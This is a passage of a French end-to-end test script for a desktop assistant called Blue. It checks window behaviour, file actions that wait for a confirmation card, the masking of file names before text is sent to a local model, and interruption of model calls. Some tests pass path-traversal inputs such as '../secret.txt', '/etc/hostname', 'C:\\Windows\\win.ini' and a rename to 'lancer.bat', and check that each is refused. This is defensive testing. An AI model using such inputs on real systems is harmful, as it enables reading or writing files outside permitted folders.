       donne : une seule notification, un seul signal, avec de quoi les reporter */
    await ditEnEntier(/^Pendant votre absence/);
    const auDemarrage = (await reps()).filter(t => /arroser les plantes|appeler le garage/.test(t)), notesDemarrage = (await notes()).map(x => x.corps);
    chk(auDemarrage.length === 1 && /^Pendant votre absence :\n• arroser les plantes, (hier )?à \d\d:\d\d\n• appeler le garage, (hier )?à \d\d:\d\d/.test(auDemarrage[0]) && notesDemarrage.length === 1 && notesDemarrage[0] === 'Pendant votre absence : arroser les plantes ; appeler le garage' && lesRappels().length === 0,
      'deux rappels manqués pendant que Blue était fermé : au démarrage, une seule notification, et Blue les dit en une fois, la page à l\'écoute', { auDemarrage, notesDemarrage, reste: lesRappels() });
    await page.evaluate(() => window.blue.fermer()); await attendre(800);

    console.log('═══ LA FENÊTRE');
    const fen = await app.evaluate(({ BrowserWindow, screen }) => { const w = BrowserWindow.getAllWindows()[0], b = w.getBounds(), wa = screen.getPrimaryDisplay().workArea; return { fond: w.getBackgroundColor(), premierPlan: w.isAlwaysOnTop(), haut: b.y === wa.y, centre: Math.abs(b.x + b.width / 2 - (wa.x + wa.width / 2)) <= 1, traverse: global.blueEtat.traverse }; });
    chk(/^#0{6,8}$/.test(fen.fond) && fen.premierPlan && fen.haut && fen.centre, 'une fenêtre transparente, toujours au premier plan, en haut au centre de l\'écran', fen);
    chk(fen.traverse === true, 'au repos, les clics la traversent', fen);
    /* l'île ouverte (600 × 340 au plus depuis le 01/12/2026, le propriétaire trouvant le chat trop long ; 390 avant ; 60 de
       plus le temps d'une carte qui attend) et Blue qui dépasse tiennent dans la fenêtre : à 440 px de haut, le bas de la
       discussion et son champ étaient coupés */
    const tient = await page.evaluate(() => { const i = window.blue.ile, b = window.Blue && i; if (!b) return null; const v = i.view; i.view = 'prompt'; const m = i.mode; i.mode = 'expanded'; i.updateTargets(); const r = { w: i.w.target, h: i.h.target, W: innerWidth, H: innerHeight }; i.mode = m; i.view = v; i.updateTargets(); return r; });
    /* (02/12/2026) la fenêtre couvre l'écran de travail en haut comme posée, pour que Blue vole sans saut d'un mode à
       l'autre : plus de « sans marge de trop » */
    chk(tient && tient.h <= 340 && tient.w <= tient.W && tient.h + 60 + 60 <= tient.H, 'l\'île ouverte pour parler (300 de haut au plus depuis le 02/12/2026, 60 de plus pour une carte) et Blue qui dépasse tiennent dans la fenêtre du bureau, qui couvre l\'écran de travail', tient);
    const W = await page.evaluate(() => innerWidth);
    /* le processus principal lit aussi le vrai curseur (toutes les 40 ms) et
       l'envoie s'il bouge : on redonne la position voulue jusqu'à l'état
       attendu, 5 s au plus (sur macOS en CI, le vrai curseur passait entre-temps) */
    const viser = async (p, voulu) => { let v; for (let n = 0; n < 25 && v !== voulu; n++) { await app.evaluate(({ BrowserWindow }, p) => BrowserWindow.getAllWindows()[0].webContents.send('curseur', p), p); await attendre(200); v = await app.evaluate(() => global.blueEtat.traverse); } return v; };
    /* caché, Blue n'a plus de hauteur (le propriétaire, 01/12/2026 : sa lèvre et sa bande passaient devant le champ de
       recherche d'une application ; « 3. Invisible, comme Mochi sur PC ») : le haut de l'écran reste à l'application de
       dessous ; un curseur qui ne fait qu'y passer ne donne pas les clics à Blue ; s'il s'y tient, Blue sort et les prend */
    await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.etats.forceHidden(); }); await attendre(600);
    const cacheF = await page.evaluate(() => { const i = window.blue.ile; return { mode: i.mode, haut: Math.round(i.h.target), levre: !!document.querySelector('#blueIle .blue-levre') }; });
    const prises0 = await app.evaluate(() => global.blueEtat.prises);
    await app.evaluate(({ BrowserWindow }, p) => { const w = BrowserWindow.getAllWindows()[0].webContents; w.send('curseur', p); w.send('curseur', { x: -1e4, y: -1e4 }); }, { x: W / 2, y: 4 });
    await attendre(900);
    const passe = await app.evaluate(() => ({ prises: global.blueEtat.prises, traverse: global.blueEtat.traverse })), modePasse = await page.evaluate(() => window.blue.ile.mode);
    const surBlue = await viser({ x: W / 2, y: 4 }, false);
    const sorti = await page.evaluate(() => { const i = window.blue.ile; return { mode: i.mode, cible: Math.round(i.w.target) + '×' + Math.round(i.h.target) }; });
    const loin = await viser({ x: -1e4, y: -1e4 }, true);
    chk(cacheF.mode === 'hidden' && cacheF.haut === 0 && !cacheF.levre && typeof prises0 === 'number' && passe.prises === prises0 && passe.traverse === true && modePasse === 'hidden'
      && surBlue === false && sorti.mode === 'compact' && sorti.cible === '240×32' && loin === true,
      'caché, Blue ne montre rien en haut de l\'écran et laisse les clics à l\'application de dessous ; un curseur qui passe ne le réveille pas ; s\'il s\'y tient, la bande sort (240 × 32) et prend les clics ; parti, ils traversent de nouveau', { cacheF, prises0, passe, modePasse, surBlue, sorti, loin });
    /* au repos (01/12/2026, l'idée 20 de la page « Mochi et Oleo » : « super sur cette base apportes des amélioration à
       blue ») : si la personne choisit « lui seul » dans Personnaliser, une toute petite île de 80 × 24 reste en haut ; elle
       se voit, donc elle garde les clics dès que le curseur y est (un clic l'ouvre), sans attendre que la bande sorte ;
       ailleurs en haut de l'écran, les clics restent à l'application de dessous */
    await page.evaluate(() => { window.blue.etats.forceHidden(); window.blue.regler({ repos: 'lui' }); }); await attendre(900);
    const reposB = await page.evaluate(() => { const i = window.blue.ile, r = document.getElementById('blueIle').getBoundingClientRect(); return { mode: i.mode, cible: Math.round(i.w.target) + '×' + Math.round(i.h.target), rect: Math.round(r.width) + '×' + Math.round(r.height), choix: [...document.querySelectorAll('#blueIle [data-regle="repos"]')].map(b => b.getAttribute('aria-label')).join('|') }; });
    const surPetite = await page.evaluate(() => { const i = window.blue.ile; window.blue.curseur(innerWidth / 2, 12); const a = { sur: !!i.surRepos, dedans: !!i.inside, mode: i.mode }; window.blue.curseur(innerWidth / 2 + 200, 12); a.aCote = !!i.surRepos; window.blue.curseur(-1e4, -1e4); return a; });
    const prisR = await viser({ x: W / 2, y: 12 }, false);
    const loinR = await viser({ x: -1e4, y: -1e4 }, true);
    await page.evaluate(() => { window.blue.regler({ repos: 'rien' }); window.blue.etats.forceHidden(); }); await attendre(600);
    const sansRepos = await page.evaluate(() => { const i = window.blue.ile; return Math.round(i.w.target) + '×' + Math.round(i.h.target); });
    chk(reposB.mode === 'hidden' && reposB.cible === '80×24' && reposB.rect === '80×24' && reposB.choix === 'Rien|Lui seul|L\'heure|Prochain rendez-vous|Sa bande, toujours' && surPetite.sur && !surPetite.dedans && surPetite.mode === 'hidden' && !surPetite.aCote
      && prisR === false && loinR === true && sansRepos === '176×0',
      'au repos, si on le choisit (« lui seul »), une toute petite île de 80 × 24 reste en haut : elle garde les clics dès que le curseur y est, pas à côté ; « rien » la retire', { reposB, surPetite, prisR, loinR, sansRepos });
    /* son bouton dans la barre des tâches (le propriétaire, 27/11/2026 : « quand j'ouvre WhatsApp … il est bien sur la barre
       de tâche ») : un clic dessus donne le focus à la fenêtre sans que le curseur soit sur Blue, et Blue s'ouvre ; un clic sur
       Blue lui-même ne l'ouvre pas en plus. La barre de Windows est simulée ici : le focus est émis sur la fenêtre, le bouton
       ne répondant en essai que le temps de cette partie (blueEtat.barreEssai) */
    const focusBarre = () => app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); w.emit('focus'); return true; });
    await app.evaluate(() => { global.blueEtat.barreEssai = true; });
    await page.evaluate(() => window.blue.fermer()); await attendre(800);
    const modeAvant = await page.evaluate(() => window.blue.ile.mode);
    await focusBarre();
    await page.waitForFunction(() => window.blue.ile.mode === 'expanded', null, { polling: 100, timeout: 4000 }).catch(() => {});
    const parBarre = await page.evaluate(() => window.blue.ile.mode);
    await page.evaluate(() => window.blue.fermer()); await attendre(800);
    const surLui = await viser({ x: W / 2, y: 4 }, false); await focusBarre(); await attendre(900);
    const parLui = await page.evaluate(() => window.blue.ile.mode);
    await viser({ x: -1e4, y: -1e4 }, true);
    await app.evaluate(() => { global.blueEtat.barreEssai = false; });
    await page.evaluate(() => window.blue.fermer()); await attendre(600);
    chk(modeAvant !== 'expanded' && parBarre === 'expanded' && surLui === false && parLui !== 'expanded',
      'son bouton dans la barre des tâches, quand il est réglé : un clic dessus (la fenêtre prend le focus, le curseur ailleurs) ouvre Blue ; un clic sur Blue lui-même ne l\'ouvre pas en plus', { modeAvant, parBarre, surLui, parLui });
    /* le propriétaire, 01/12/2026, devant sa zone de notification : « je préfère que blue soit uniquement [là] plutôt que
       dans la barre de tâche quand il tourne » : plus de bouton dans la barre des tâches ; « barreDesTaches » dans blue.json
       le rend, sous Windows seul (ce que le processus principal décide, pour chaque système) */
    const barre = await app.evaluate(() => { const b = global.blueEtat.barreDe; return typeof b === 'function' ? [b('win32', {}), b('win32', { barreDesTaches: true }), b('win32', { barreDesTaches: 'oui' }), b('linux', { barreDesTaches: true }), b('darwin', {})] : null; });
    chk(!!barre && barre.join() === 'false,true,false,false,false', 'pas de bouton dans la barre des tâches quand il tourne : son icône près de l\'horloge suffit ; « barreDesTaches » dans blue.json le rend, sous Windows seul', barre);
    /* la personne clique dans une autre application (le propriétaire, 27/11/2026 : l'île ne se replie plus d'elle-même ; elle
       se replie quand on clique ailleurs, comme une fenêtre qui passe derrière) : la fenêtre perd le focus, l'île ouverte se
       replie ; épinglée, elle reste. La perte du focus est émise sur la fenêtre, le repli ne répondant en essai que le temps
       de cette partie (blueEtat.repliEssai) */
    const perteFocus = () => app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); w.emit('blur'); return true; });
    await app.evaluate(() => { global.blueEtat.repliEssai = true; });
    await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.ouvrir(); });
    await page.waitForFunction(() => window.blue.ile.mode === 'expanded', null, { polling: 100, timeout: 4000 }).catch(() => {});
    await perteFocus(); await page.waitForFunction(() => window.blue.ile.mode !== 'expanded', null, { polling: 100, timeout: 4000 }).catch(() => {});
    const apresClicAilleurs = await page.evaluate(() => window.blue.ile.mode);
    await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
    await perteFocus(); await attendre(800);
    const epinglee = await page.evaluate(() => window.blue.ile.mode);
    await app.evaluate(() => { global.blueEtat.repliEssai = false; });
    await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(600);
    chk(apresClicAilleurs !== 'expanded' && epinglee === 'expanded', 'un clic dans une autre application (la fenêtre perd le focus) replie l\'île ouverte ; épinglée, elle reste ouverte', { apresClicAilleurs, epinglee });

    console.log('═══ LES FICHIERS, APRÈS LEUR CARTE');
    await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
    const dire = async q => {
      /* la personne ouvre d'abord la discussion si elle ne l'est pas : depuis le 29/11/2026, un signal reçu l'île repliée
         s'ouvre en alerte, qui se replie seule (avant, il laissait la discussion ouverte) */
      await page.evaluate(() => { const i = window.blue.ile; if (i.mode !== 'expanded' || i.view !== 'prompt') window.blue.ouvrir(); });
      const n = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await page.fill('#blueQ', q); await page.press('#blueQ', 'Enter');
      await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !document.getElementById('blueQ').disabled, n, { timeout: 10000 }).catch(() => {});
      await attendre(700);
      /* la réponse se lit une fois écrite : le champ revient dès qu'elle commence, et sous Windows, en CI (14/11/2026), une
         phrase longue s'écrivait encore 0,7 s plus tard (le carnet de bord, lu à moitié) ; on attend qu'il ait fini, 15 s au plus */
      await page.waitForFunction(() => !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled, null, { polling: 100, timeout: 15000 }).catch(() => {});
      return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
    };
    /* la carte de la dernière réponse : ses boutons n'arrivent qu'une fois sa phrase écrite ; on les attend, puis on clique
       l'élément lui-même (un clic à des coordonnées tombait parfois à côté pendant que l'île grandissait, en CI sous Linux) */
    const confirmer = async () => { const ok = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null); if (ok) await ok.evaluate(b => b.click()); await attendre(1500);
      /* la réponse se lit une fois écrite : sous Windows, en CI (13/11/2026), la corbeille a pris plus que cette seconde et demie,
         et « C'est » a été lu au milieu de sa frappe ; tant que la carte écrit ou que Blue parle, on attend, six secondes au plus */
      await page.waitForFunction(() => { const q = document.getElementById('blueQ'), b = window.blue; return !!q && !q.disabled && !(b && b.ile && b.ile.engine.parle); }, null, { polling: 100, timeout: 6000 }).catch(() => {});
      return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''); };
    const f = n => path.join(docs, n);
    let r = await dire('Crée un fichier courses.txt avec du pain');
    chk(/Je crée ce fichier/.test(r) && !fs.existsSync(f('courses.txt')), 'créer : une carte d\'abord, rien n\'est écrit', r);
    r = await confirmer();
    chk(fs.existsSync(f('courses.txt')) && fs.readFileSync(f('courses.txt'), 'utf8') === 'du pain\n' && /C'est fait/.test(r), 'après « Confirmer », le fichier est créé avec son contenu', { r, contenu: fs.existsSync(f('courses.txt')) && fs.readFileSync(f('courses.txt'), 'utf8') });
    r = await dire('Lis courses.txt');
    chk(/du pain/.test(r), 'lire : il dit ce que contient le fichier', r);
    r = await dire('Ajoute du lait à courses.txt'); r = await confirmer();
    chk(fs.readFileSync(f('courses.txt'), 'utf8') === 'du pain\ndu lait\n', 'ajouter une ligne, après sa carte', fs.readFileSync(f('courses.txt'), 'utf8'));
    r = await dire('Remplace pain par riz dans courses.txt'); r = await confirmer();
    const versions = fs.readdirSync(path.join(donnees, 'versions'));
    chk(fs.readFileSync(f('courses.txt'), 'utf8') === 'du riz\ndu lait\n' && versions.length === 2, 'remplacer un mot, et chaque ancienne version est gardée', { contenu: fs.readFileSync(f('courses.txt'), 'utf8'), versions });
    r = await dire('Supprime existant.txt');
    const avantConfirmer = fs.existsSync(f('existant.txt'));
    r = await confirmer();
    chk(avantConfirmer && (!fs.existsSync(f('existant.txt')) && /corbeille/.test(r) || /n'a pas été fait/.test(r) && fs.existsSync(f('existant.txt'))), 'supprimer : à la corbeille après la carte (ou un refus net si le système n\'a pas de corbeille), jamais effacé avant', { avantConfirmer, apres: fs.existsSync(f('existant.txt')), r });
    /* un dossier (le propriétaire, 12/11/2026 : « je lui ai demandé de créer un dossier, il n'a pas pu ») : une carte,
       puis il existe ; dans un dossier nommé aussi ; « Annuler » retire le dernier, vide */
    r = await dire('Crée un dossier Factures 2026');
    const dossierAvant = fs.existsSync(f('Factures 2026'));
    const rDossier = await confirmer();
    r = await dire('Crée le dossier Devis dans « Factures 2026 »'); const rDevis = await confirmer();
    const devisCree = fs.existsSync(path.join(f('Factures 2026'), 'Devis')) && fs.statSync(path.join(f('Factures 2026'), 'Devis')).isDirectory();
    const annuler = await page.waitForSelector('#blueIle [data-annuler]', { timeout: 5000 }).catch(() => null); if (annuler) await annuler.evaluate(b => b.click());
    await page.waitForFunction(() => /Annulé/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), null, { timeout: 8000 }).catch(() => {});
    chk(!dossierAvant && fs.existsSync(f('Factures 2026')) && fs.statSync(f('Factures 2026')).isDirectory() && /C'est fait : le dossier « Factures 2026 »/.test(rDossier) && devisCree && /dans « Factures 2026 »/.test(rDevis) && !fs.existsSync(path.join(f('Factures 2026'), 'Devis')) && fs.existsSync(f('Factures 2026')),
      'créer un dossier : une carte, puis il existe ; un autre dans un dossier nommé ; « Annuler » retire le dernier créé', { dossierAvant, rDossier, rDevis, devisCree, reste: fs.existsSync(path.join(f('Factures 2026'), 'Devis')) });
    /* le fil lumineux de « il agit » au bord de tout l'écran, pas autour de sa fenêtre (le propriétaire, 12/11/2026 : « les
       voyants ne sont pas à la bordure de l'écran mais à quelques centimètres autour de l'île ») */
    await page.evaluate(() => window.blue.agir('essaie…'));
    const lit = async voulu => { let v = null; for (let n = 0; n < 40; n++) { v = await app.evaluate(({ BrowserWindow, screen }) => { const b = screen.getPrimaryDisplay().workArea, h = BrowserWindow.getAllWindows().find(w => /halo\.html#seul$/.test(w.webContents.getURL())); return { etat: global.blueEtat.halo, visible: !!h && h.isVisible(), plein: !!h && (g => g.x <= b.x + 2 && g.y <= b.y + 2 && g.x + g.width >= b.x + b.width - 2 && g.y + g.height >= b.y + b.height - 2)(h.getBounds()), taille: h ? [h.getBounds(), b] : null, traverse: !!h && !h.isFocusable() }; }); if (v.visible === voulu) break; await attendre(100); } return v; };
    const allume = await lit(true), dedans = await page.evaluate(() => document.querySelector('.blue-halo').classList.contains('on'));
    await page.evaluate(() => window.blue.agir('')); const eteint = await lit(false);
    chk(allume.etat && allume.visible && allume.plein && allume.traverse && !dedans && !eteint.etat && !eteint.visible,
      'quand il agit, le fil lumineux fait le tour de tout l\'écran, au moins sa zone utile (une fenêtre plein écran que les clics traversent), pas celui de sa fenêtre ; il s\'éteint avec l\'action', { allume, dedans, eteint });
    /* sous Windows en plus : l'antislash, un autre lecteur, un partage réseau */
    const win = process.platform === 'win32', secret = path.join(tmp, 'secret.txt');
    const evasions = await page.evaluate(async ({ win, secret }) => {
      const essais = [() => window.bureau.fichiers.lire({ r: 0, p: '../secret.txt' }), () => window.bureau.fichiers.creer(0, '../evade.txt', 'x'), () => window.bureau.fichiers.lire({ r: 3, p: 'courses.txt' }), () => window.bureau.fichiers.ecrire({ r: 0, p: '/etc/hostname' }, 'x'), () => window.bureau.fichiers.lire({ r: 0, p: secret })];
      if (win) essais.push(() => window.bureau.fichiers.lire({ r: 0, p: '..\\secret.txt' }), () => window.bureau.fichiers.lire({ r: 0, p: 'C:\\Windows\\win.ini' }), () => window.bureau.fichiers.lire({ r: 0, p: '\\\\serveur\\partage\\x.txt' }), () => window.bureau.fichiers.creer(0, '..\\evade.txt', 'x'));
      const out = []; for (const e of essais) { try { await e(); out.push('accepté'); } catch (x) { out.push('refusé'); } } return out;
    }, { win, secret });
    chk(evasions.every(x => x === 'refusé') && !fs.existsSync(path.join(tmp, 'evade.txt')), 'un chemin hors du dossier permis est refusé par le processus principal', evasions);

    console.log('═══ LES FICHIERS PROPOSÉS PAR L\'IA (C2)');
    fs.writeFileSync(f('brouillon.txt'), 'texte secret du brouillon\n'); fs.writeFileSync(f('facture-mars-1.txt'), 'montant secret\n'); fs.writeFileSync(f('facture-mars-2.txt'), 'x\n'); fs.writeFileSync(f('garder.txt'), 'à garder\n'); fs.mkdirSync(f('Archives'));
    r = await dire('Peux-tu donner à brouillon.txt le nom final.txt ?');
    const avantRenommer = fs.existsSync(f('brouillon.txt')) && !fs.existsSync(f('final.txt'));
    r = await confirmer();
    chk(avantRenommer && !fs.existsSync(f('brouillon.txt')) && fs.readFileSync(f('final.txt'), 'utf8') === 'texte secret du brouillon\n', 'l\'IA propose de renommer : une carte, puis le fichier est renommé, son contenu intact', { avantRenommer, r });
    r = await dire('Range toutes mes factures dans un nouveau dossier Mars');
    const carteRange = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? [...c.querySelectorAll('.blue-coche')].map(x => x.textContent) : []; });
    r = await confirmer();
    chk(carteRange.length === 2 && carteRange.every(x => /facture-mars/.test(x)) && fs.existsSync(f('Mars/facture-mars-1.txt')) && fs.existsSync(f('Mars/facture-mars-2.txt')) && fs.existsSync(f('garder.txt')), 'ranger par motif : une seule carte avec les deux factures, puis un nouveau dossier qui les reçoit', { carteRange, r });
    r = await dire('Peux-tu mettre courses.txt et final.txt dans Archives ?'); r = await confirmer();
    chk(fs.existsSync(f('Archives/courses.txt')) && fs.existsSync(f('Archives/final.txt')), 'ranger deux fichiers nommés dans un dossier existant, nommé masqué (DOSSIER_1)', { r, archives: fs.readdirSync(f('Archives')) });
    /* une tournure qu'aucune règle du poste ne prend (« peux-tu jeter garder.txt ? » se lit maintenant « jette garder.txt »,
       une carte du poste) : elle part vers le modèle, qui y invente un nom en clair */
    r = await dire('garder.txt ne sert plus, il faudrait le jeter');
    const carteForgee = await page.evaluate(() => !!document.querySelector('#blueIle .blue-rep:last-child .blue-carte'));
    chk(!carteForgee && fs.existsSync(f('garder.txt')), 'un nom de fichier en clair inventé par le modèle est refusé : pas de carte, rien ne bouge', { carteForgee, r });
    /* une tournure libre (le propriétaire, 20/11/2026 : « s'il y a une IA, les phrases doivent marcher peu importe le sens,
       tant que l'idée y est ») : aucune règle ne la lit ; elle part masquée avec ce que Blue fait lui-même (<capacites>),
       le modèle la rend réécrite à la manière des phrases de l'outil, Blue la démasque sur le poste et la repasse par ses
       outils : la carte du courriel, avec le vrai fichier et la vraie adresse ; rien ne s'ouvre avant « Ouvrir » */
    const avantT = recus.length, nCapa = capacitesRecues.length;
    r = await dire('fais passer garder.txt à paul@exemple.fr par mail');
    const tournure = await page.evaluate(() => ({ carte: ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || '').replace(/\s+/g, ' '), pas: [...document.querySelectorAll('#blueIle .blue-act .blue-pas-t')].map(x => x.textContent) }));
    const partiT = recus.slice(avantT).join('\n'), capaT = capacitesRecues.slice(nCapa).join('\n');
    /* ce qui vient de la personne : la demande et les échanges (l'aide de Blue, partie avec, cite paul@exemple.fr en exemple) */
    const personneT = recus.slice(avantT).map(b => { try { const u = (JSON.parse(b).messages || []).filter(x => x.role === 'user').pop().content || ''; return ['demande', 'echanges'].map(k => (new RegExp('<' + k + '>([\\s\\S]*?)</' + k + '>').exec(u) || ['', ''])[1]).join('\n'); } catch (e) { return b; } }).join('\n');
    const condT = { un: recus.length === avantT + 1, masquee: /fais passer FICHIER_1 à COURRIEL_1 par mail/.test(partiT) && !/garder\.txt|paul@/.test(personneT), sansFichier: !/garder\.txt|courses\.txt|brouillon\.txt/.test(capaT),
      phrases: /préparer un courriel avec ses pièces jointes[^\n]*« Envoie notes\.md à paul@exemple\.fr »/.test(capaT.replace(/\\n/g, '\n')), carte: /garder\.txt/.test(tournure.carte) && /paul@exemple\.fr/.test(tournure.carte), compris: tournure.pas.includes('Compris : « Envoie garder.txt à paul@exemple.fr »') };
    chk(Object.values(condT).every(Boolean),
      'une tournure libre : partie masquée avec ce que Blue fait lui-même (ses phrases types, aucun fichier de la personne), réécrite par le modèle, démasquée sur le poste, elle ouvre la carte du courriel avec le vrai fichier et la vraie adresse ; le travail dit ce que Blue a compris', { condT, n: recus.length - avantT, tournure: tournure.carte, capa: (capaT.match(/- préparer un courriel[^\\]*/) || [''])[0].slice(0, 300) });
    await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(800);
    /* (02/12/2026) le trousseau du système ne se lit pas pour une demande de courriel quand Microsoft 365 n'est pas réglé :
       sous macOS, le lire peut ouvrir une fenêtre du système et arrêter Blue tant que personne n'y répond (la CI s'y est
       figée une heure, à cette demande-ci). On compte ici les lectures que le processus principal en fait. */
    const lusAvant = await app.evaluate(({ safeStorage }) => { if (!global.__trousseau) { global.__trousseau = { n: 0 }; const v = safeStorage.isEncryptionAvailable.bind(safeStorage); safeStorage.isEncryptionAvailable = () => { global.__trousseau.n++; return v(); }; } return global.__trousseau.n; });
    r = await dire('Envoie garder.txt à paul@exemple.fr');
    const lusApres = await app.evaluate(() => global.__trousseau.n), etatMS = await page.evaluate(() => window.bureau.microsoft.etat());
    chk(/paul@exemple\.fr/.test(await page.evaluate(() => ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || ''))) && lusApres === lusAvant && etatMS.regle === false && etatMS.garde === false,
      'une demande de courriel ne lit pas le trousseau du système quand Microsoft 365 n\'est pas réglé (sous macOS, cette lecture peut arrêter Blue sur une fenêtre du système)', { lusAvant, lusApres, etatMS });
    await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(800);
    /* une demande réécrite n'ouvre rien d'elle-même : « Va sur YouTube », que la personne n'a pas tapé, passe par une carte */
    const sysT = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
    r = await dire('mets moi youtube stp');
    const carteYT = await page.evaluate(() => ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || '').replace(/\s+/g, ' '));
    const ouvertsT = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sysT);
    chk(/J'ouvre YouTube \?/.test(r) && /YouTube/.test(carteYT) && /Ouvrir/.test(carteYT) && !ouvertsT.length,
      'une demande que l\'IA a réécrite n\'ouvre rien d\'elle-même : « Va sur YouTube » attend sa carte, et rien ne s\'est ouvert', { r, carteYT, ouvertsT });
    await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(800);
    const tout = recus.join('\n');
    chk(cles.length >= 4 && cles.every(c => !c.cle && c.modele === 'llama3.2'), 'l\'IA du poste réglée dans blue.json (Ollama) répond sans clé, et aucune clé ne part', { appels: cles.length, cles: [...new Set(cles.map(c => (c.cle ? 'clé' : 'sans clé') + ' · ' + c.modele))] });
    chk(recus.length >= 4 && !/brouillon|final\.txt|facture-mars|courses\.txt|Archives|texte secret|montant secret/.test(tout) && /FICHIER_1/.test(tout) && /DOSSIER_1/.test(tout), 'le modèle n\'a reçu ni un nom de fichier ou de dossier en clair, ni un contenu : seulement des étiquettes', { appels: recus.length, fuite: (tout.match(/brouillon|final\.txt|facture-mars|courses\.txt|Archives|texte secret|montant secret/g) || []).slice(0, 5) });
    const refus = await page.evaluate(async () => {
      const out = []; const essais = [() => window.bureau.fichiers.renommer({ r: 0, p: 'garder.txt' }, 'lancer.bat'), () => window.bureau.fichiers.renommer({ r: 0, p: 'garder.txt' }, '../dehors.txt'), () => window.bureau.fichiers.deplacer({ r: 0, p: 'garder.txt' }, { r: 0, p: '../dehors' }, true), () => window.bureau.fichiers.deplacer({ r: 0, p: 'garder.txt' }, { r: 0, p: 'Mars' }, false).then(() => window.bureau.fichiers.deplacer({ r: 0, p: 'Mars/garder.txt' }, { r: 0, p: 'Mars' }, false))];
      for (const e of essais) { try { await e(); out.push('accepté'); } catch (x) { out.push('refusé'); } } return out;
    });
    chk(refus[0] === 'refusé' && refus[1] === 'refusé' && refus[2] === 'refusé' && refus[3] === 'refusé' && !fs.existsSync(path.join(tmp, 'dehors')), 'renommer en programme, sortir du dossier permis, écraser : refusés par le processus principal', refus);
    /* deux nombres de part et d'autre d'un point ne sont pas un nom de fichier : une date, une heure, un nombre partent
       tels quels (le modèle recevait FICHIER_3 au lieu de la date) ; un nom, même à l'extension en chiffres, part masqué */
    const demandeDe = b => { try { const m = JSON.parse(b).messages || []; return (/<demande>([\s\S]*?)<\/demande>/.exec((m.filter(x => x.role === 'user').pop() || {}).content || '') || [])[1] || ''; } catch (e) { return ''; } };
    const avantNoms = recus.length;
    r = await dire('Peux-tu envoyer rapport.txt et notes.001 (3.5 Mo) à Paul le 03.11 à 12.30 ?');
    const demandeNoms = recus.length > avantNoms ? demandeDe(recus[recus.length - 1]) : '';
    chk(recus.length === avantNoms + 1 && ['03.11', '12.30', '(3.5 Mo)'].every(x => demandeNoms.includes(x)) && /FICHIER_1 et FICHIER_2/.test(demandeNoms) && !/FICHIER_3/.test(demandeNoms) && !/rapport\.txt|notes\.001/.test(recus.slice(avantNoms).join('\n')),
      'une date (03.11), une heure (12.30) ou un nombre (3.5) ne sont pas des noms de fichiers : ils partent tels quels vers le modèle ; rapport.txt et notes.001 partent masqués', { demande: demandeNoms, appels: recus.length - avantNoms, r });
    r = await dire('Ouvre le rapport du 03.11');
    chk(!/Je ne trouve pas « 03\.11 »/.test(r), 'les règles du poste non plus : « ouvre le rapport du 03.11 » ne cherche pas un fichier « 03.11 »', r);
    /* « Arrêter » pendant un appel au modèle : la page interrompt aussi l'appel dans le processus principal (ia.arreter),
       dont le relais ferme aussitôt la requête au service (elle restait ouverte jusqu'à sa réponse) ; Blue dit « D'accord,
       j'arrête. ». Le faux service tient ouverte une demande qui dit « longuement » */
    tenue = null;
    const nArret = (await reps()).length;
    await page.fill('#blueQ', 'Réfléchis longuement : quelle est la capitale du Chili ?'); await page.press('#blueQ', 'Enter');
    for (let i = 0; i < 100 && !tenue; i++) await attendre(100);
    const arretVu = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-r="send"]'), a = !!b && b.classList.contains('arret'); if (a) b.click(); return a; });
    const tArret = Date.now();
    for (let i = 0; i < 30 && tenue && !tenue.coupee; i++) await attendre(100);
    /* les phrases seules, sans le bouton « Annuler · N s » qui suit la dernière réponse */
    const phrasesDepuis = n => page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(r => ((r.querySelector('.blue-txt') || {}).textContent || '')), n);
    for (let i = 0; i < 50 && !(await phrasesDepuis(nArret)).length; i++) await attendre(100);
    await attendre(500);
    const apresArret = await phrasesDepuis(nArret), coupee = tenue && tenue.coupee ? tenue.coupee - tArret : null;
    chk(!!tenue && arretVu && coupee !== null && coupee < 1500 && apresArret.join('|') === 'D\'accord, j\'arrête.',
      '« Arrêter » pendant un appel au modèle : il s\'interrompt aussi dans le processus principal, la requête au service fermée aussitôt (moins d\'une seconde et demie), et Blue dit « D\'accord, j\'arrête. »', { recue: !!tenue, arretVu, coupee, apresArret });
    /* le pont lui-même : un appel interrompu par son numéro se règle aussitôt (rien n'attend plus dans la page), sa requête
       fermée ; un numéro inconnu ou mal formé, ou déjà servi, n'interrompt rien */
    tenue = null;
